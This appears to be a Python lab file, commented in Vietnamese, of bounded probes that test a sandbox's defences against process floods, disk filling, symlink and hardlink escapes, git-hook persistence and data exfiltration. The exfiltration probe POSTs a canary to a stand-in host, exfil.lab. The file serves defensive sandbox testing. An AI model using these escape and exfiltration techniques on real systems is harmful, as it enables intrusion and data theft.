"""Sáu probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như chưa chứng minh được phòng thủ, được ASR tính như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import sys
import urllib.error
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:
        return classify_error("fork_bomb", e, {errno.EAGAIN})
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        return classify_error("disk_fill", e, {errno.ENOSPC, errno.EDQUOT, errno.EFBIG})
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError as e:
        return classify_error("link", e, {errno.EACCES, errno.EPERM, errno.EROFS})
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except urllib.error.HTTPError as e:
        print(f"exfiltration: HTTP {e.code}: {e.reason}", file=sys.stderr)
        return "blocked" if e.code == 403 else f"error: HTTP {e.code}"
    except OSError as e:
        reason = getattr(e, "reason", e)
        error = reason if isinstance(reason, OSError) else e
        return classify_error("exfiltration", error, {errno.ENETUNREACH, errno.EACCES, errno.EPERM})


def classify_error(probe: str, error: OSError, expected: set[int]) -> str:
    """Giữ bằng chứng lỗi thật; lỗi không liên quan không được tính blocked."""
    print(f"{probe}: {type(error).__name__}: errno={error.errno}: {error}", file=sys.stderr)
    return "blocked" if error.errno in expected else f"error: {error}"


def git_hook_probe() -> str:
    """Ghi tối đa 26 byte vào file mồi duy nhất; không tạo hook có thể thực thi."""
    import tempfile
    hook_dir = os.environ.get("D24_HOOK_DIR", os.path.abspath(".git/hooks"))
    target = None
    try:
        with tempfile.NamedTemporaryFile(prefix="d24-inert-", dir=hook_dir, delete=False) as f:
            target = f.name
            f.write(b"lab inert persistence test")
        return "LEAKED"
    except OSError as e:
        result = classify_error("git_hook", e, {errno.EACCES, errno.EPERM, errno.EROFS})
        return "blocked" if result == "blocked" else "LEAKED"
    finally:
        if target is not None:
            os.unlink(target)
